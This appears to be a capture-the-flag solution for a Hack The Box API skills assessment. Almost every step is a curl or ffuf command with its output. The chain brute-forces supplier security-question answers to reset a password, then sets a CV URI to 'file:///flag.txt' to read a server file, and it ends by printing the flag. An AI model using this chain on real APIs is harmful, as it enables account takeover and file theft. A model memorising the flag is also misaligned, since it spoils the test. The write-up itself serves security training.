---
icon: plug
noIndex: true
---


# Skills assessment

## Skills Assessment

### Scenario

After reporting all vulnerabilities in versions v0 and v1 of `Inlanefreight E-Commerce Marketplace`, the admin attempted to patch all of them in v2:

![Swagger UI for Inlanefreight E-Commerce Marketplace API version v2. Security vulnerabilities in v1 have been addressed. Sections include Authentication, Customers, Products, Roles, Supplier-Companies, and Suppliers.](https://academy.hackthebox.com/storage/modules/268/Skills_Assessment_Image_1.png)

However, new junior developers have implemented additional functionalities in v2, and the admin is concerned that they may have introduced new vulnerabilities. Assess the security of the new web API version and apply everything you have learned throughout the module to compromise it.

<details>

<summary>Submit the contents of the flag at '/flag.txt'.</summary>

{% code overflow="wrap" %}
```bash
curl -X 'POST' \
  'http://154.57.164.72:31837/api/v2/authentication/customers/sign-in' \
  -H 'accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{
  "Email": "htbpentester@hackthebox.com",
  "Password": "HTBPentester"
}'
```
{% endcode %}

* eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6Imh0YnBlbnRlc3RlckBoYWNrdGhlYm94LmNvbSIsImh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd3MvMjAwOC8wNi9pZGVudGl0eS9jbGFpbXMvcm9sZSI6WyJTdXBwbGllcnNfR2V0IiwiU3VwcGxpZXJzX0dldEFsbCJdLCJleHAiOjE3NzY3Njk2MTEsImlzcyI6Imh0dHA6Ly9hcGkuaW5sYW5lZnJlaWdodC5odGIiLCJhdWQiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIn0.oMmdlKNsGqfvIFblFhqO-UwnaMV7xmNkr6jx9xgsLxpxJdosT7A5n7CnA4q77pAK1iyVhH9K5gFGjCOnuW8Zdg

role :

{% code overflow="wrap" %}
```bash
curl -X 'GET' \
  'http://154.57.164.72:31837/api/v2/roles/current-user' \
  -H 'accept: application/json' \
  -H 'Authorization: Bearer eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6Imh0YnBlbnRlc3RlckBoYWNrdGhlYm94LmNvbSIsImh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd3MvMjAwOC8wNi9pZGVudGl0eS9jbGFpbXMvcm9sZSI6WyJTdXBwbGllcnNfR2V0IiwiU3VwcGxpZXJzX0dldEFsbCJdLCJleHAiOjE3NzY3Njk2MTEsImlzcyI6Imh0dHA6Ly9hcGkuaW5sYW5lZnJlaWdodC5odGIiLCJhdWQiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIn0.oMmdlKNsGqfvIFblFhqO-UwnaMV7xmNkr6jx9xgsLxpxJdosT7A5n7CnA4q77pAK1iyVhH9K5gFGjCOnuW8Zdg'
```
{% endcode %}

{% code overflow="wrap" %}
```json
{
  "roles": [
    "Suppliers_Get",
    "Suppliers_GetAll"
  ]
}
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl -s -X GET \
  'http://154.57.164.72:31837/api/v2/suppliers' \
  -H 'accept: application/json' \
  -H 'Authorization: Bearer eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6Imh0YnBlbnRlc3RlckBoYWNrdGhlYm94LmNvbSIsImh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd3MvMjAwOC8wNi9pZGVudGl0eS9jbGFpbXMvcm9sZSI6WyJTdXBwbGllcnNfR2V0IiwiU3VwcGxpZXJzX0dldEFsbCJdLCJleHAiOjE3NzY3Njk2MTEsImlzcyI6Imh0dHA6Ly9hcGkuaW5sYW5lZnJlaWdodC5odGIiLCJhdWQiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIn0.oMmdlKNsGqfvIFblFhqO-UwnaMV7xmNkr6jx9xgsLxpxJdosT7A5n7CnA4q77pAK1iyVhH9K5gFGjCOnuW8Zdg' \
| jq '.. | objects | select(.securityQuestion? and .securityQuestion != "SupplierDidNotProvideYet")'
```
{% endcode %}

{% code overflow="wrap" %}
```bash
{
  "id": "eac0c347-12e0-4435-b902-c7e22e3c9dd5",
  "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
  "name": "Patrick Howard",
  "email": "P.Howard1536@globalsolutions.com",
  "securityQuestion": "What is your favorite color?",
  "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
}
{
  "id": "b87017cd-c720-43a3-acbe-46bfbfd6e4aa",
  "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
  "name": "Luca Walker",
  "email": "L.Walker1872@globalsolutions.com",
  "securityQuestion": "What is your favorite color?",
  "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
}
{
  "id": "fafebea0-8894-4744-b7de-6c66d5749740",
  "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
  "name": "Tucker Harris",
  "email": "T.Harris1814@globalsolutions.com",
  "securityQuestion": "What is your favorite color?",
  "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
}
{
  "id": "36f17195-395f-443e-93a4-8ceee81c6106",
  "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
  "name": "Brandon Rogers",
  "email": "B.Rogers1535@globalsolutions.com",
  "securityQuestion": "What is your favorite color?",
  "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
}
{
  "id": "73ff2040-8d86-4932-bd3f-6441d648dcca",
  "companyID": "f9e58492-b594-4d82-a4de-16e4f230fce1",
  "name": "Mason Alexander",
  "email": "M.Alexander1650@globalsolutions.com",
  "securityQuestion": "What is your favorite color?",
  "professionalCVPDFFileURI": "SupplierDidNotUploadYet"
}
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl -s https://gist.githubusercontent.com/mordka/c65affdefccb7264efff77b836b5e717/raw/e65646a07849665b28a7ee641e5846a1a6a4a758/colors-list.txt > colors.txt
```
{% endcode %}

{% code overflow="wrap" %}
```bash
ffuf -w emails.txt:EMAIL -w colors.txt:COLOR \
     -u http://154.57.164.72:31837/api/v2/authentication/suppliers/passwords/resets/security-question-answers \
     -X POST \
     -H 'Content-Type: application/json' \
     -d '{"SupplierEmail": "EMAIL", "SecurityQuestionAnswer": "COLOR", "NewPassword": "PwnedPassword123"}' \
     -mr "true" \
     -mode clusterbomb \
     -t 40
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl -X 'POST' \
  'http://154.57.164.72:31837/api/v2/authentication/suppliers/sign-in' \
  -H 'accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{
  "Email": "B.Rogers1535@globalsolutions.com",
  "Password": "PwnedPassword123"
}'
```
{% endcode %}

* eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6IkIuUm9nZXJzMTUzNUBnbG9iYWxzb2x1dGlvbnMuY29tIiwiZXhwIjoxNzc2NzcxNjg3LCJpc3MiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIiwiYXVkIjoiaHR0cDovL2FwaS5pbmxhbmVmcmVpZ2h0Lmh0YiJ9.BCxtrSm4owF8n5ndH-o0YIxh45zVa9ImEUefdtUx8VoUvTGVxhaBqQG2EUsxfNqIVU5jb5J8yVampm-oCQpecw

{% code overflow="wrap" %}
```bash
curl -X 'GET' \
  'http://154.57.164.72:31837/api/v2/roles/current-user' \
  -H 'accept: application/json' \
  -H 'Authorization: Bearer eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6IkIuUm9nZXJzMTUzNUBnbG9iYWxzb2x1dGlvbnMuY29tIiwiZXhwIjoxNzc2NzcxNjg3LCJpc3MiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIiwiYXVkIjoiaHR0cDovL2FwaS5pbmxhbmVmcmVpZ2h0Lmh0YiJ9.BCxtrSm4owF8n5ndH-o0YIxh45zVa9ImEUefdtUx8VoUvTGVxhaBqQG2EUsxfNqIVU5jb5J8yVampm-oCQpecw'
```
{% endcode %}

{% code overflow="wrap" %}
```bash
{
  "errorMessage": "User does not have any roles assigned"
}
```
{% endcode %}

Identify what actions could be performed without roles.

1. change ProfessionalCVPDFFileURI

{% code overflow="wrap" %}
```bash
curl -X 'PATCH' \
  'http://154.57.164.72:31837/api/v2/suppliers/current-user' \
  -H 'accept: application/json' \
  -H 'Authorization: Bearer eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6IkIuUm9nZXJzMTUzNUBnbG9iYWxzb2x1dGlvbnMuY29tIiwiZXhwIjoxNzc2NzcxNjg3LCJpc3MiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIiwiYXVkIjoiaHR0cDovL2FwaS5pbmxhbmVmcmVpZ2h0Lmh0YiJ9.BCxtrSm4owF8n5ndH-o0YIxh45zVa9ImEUefdtUx8VoUvTGVxhaBqQG2EUsxfNqIVU5jb5J8yVampm-oCQpecw' \
  -H 'Content-Type: application/json' \
  -d '{
  "SecurityQuestion": "string",
  "SecurityQuestionAnswer": "string",
  "ProfessionalCVPDFFileURI": "file:///flag.txt",
  "PhoneNumber": "string",
  "Password": "string"
}'
```
{% endcode %}

{% code overflow="wrap" %}
```bash
{
  "SuccessStatus": true
}
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl -X 'GET' \
  'http://154.57.164.72:31837/api/v2/suppliers/current-user/cv' \
  -H 'accept: application/json' \
  -H 'Authorization: Bearer eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJodHRwOi8vc2NoZW1hcy54bWxzb2FwLm9yZy93cy8yMDA1LzA1L2lkZW50aXR5L2NsYWltcy9uYW1laWRlbnRpZmllciI6IkIuUm9nZXJzMTUzNUBnbG9iYWxzb2x1dGlvbnMuY29tIiwiZXhwIjoxNzc2NzcxNjg3LCJpc3MiOiJodHRwOi8vYXBpLmlubGFuZWZyZWlnaHQuaHRiIiwiYXVkIjoiaHR0cDovL2FwaS5pbmxhbmVmcmVpZ2h0Lmh0YiJ9.BCxtrSm4owF8n5ndH-o0YIxh45zVa9ImEUefdtUx8VoUvTGVxhaBqQG2EUsxfNqIVU5jb5J8yVampm-oCQpecw'
```
{% endcode %}

{% code overflow="wrap" %}
```bash
{
  "successStatus": true,
  "base64Data": "SFRCe2YxOTBiODBjZDU0M2E4NGIyMzZlOTJhMDdhOWQ4ZDU5fQo="
}
```
{% endcode %}

* HTB{f190b80cd543a84b236e92a07a9d8d59}

</details>
